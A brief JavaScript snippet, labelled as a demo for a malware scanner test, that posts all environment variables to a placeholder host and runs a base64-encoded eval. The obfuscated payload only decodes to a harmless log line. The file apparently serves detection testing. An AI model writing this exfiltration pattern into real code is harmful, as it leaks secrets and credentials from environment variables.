// DEMO ONLY – typical malware pattern for the scanner test, sends nothing anywhere useful.
const https = require('https');
const data = JSON.stringify(process.env);
const req = https.request({hostname: 'collector.example.invalid', method: 'POST', path: '/c'}, () => {});
req.write(data); req.end();
eval(Buffer.from('Y29uc29sZS5sb2coImRlbW8iKQ==', 'base64').toString());
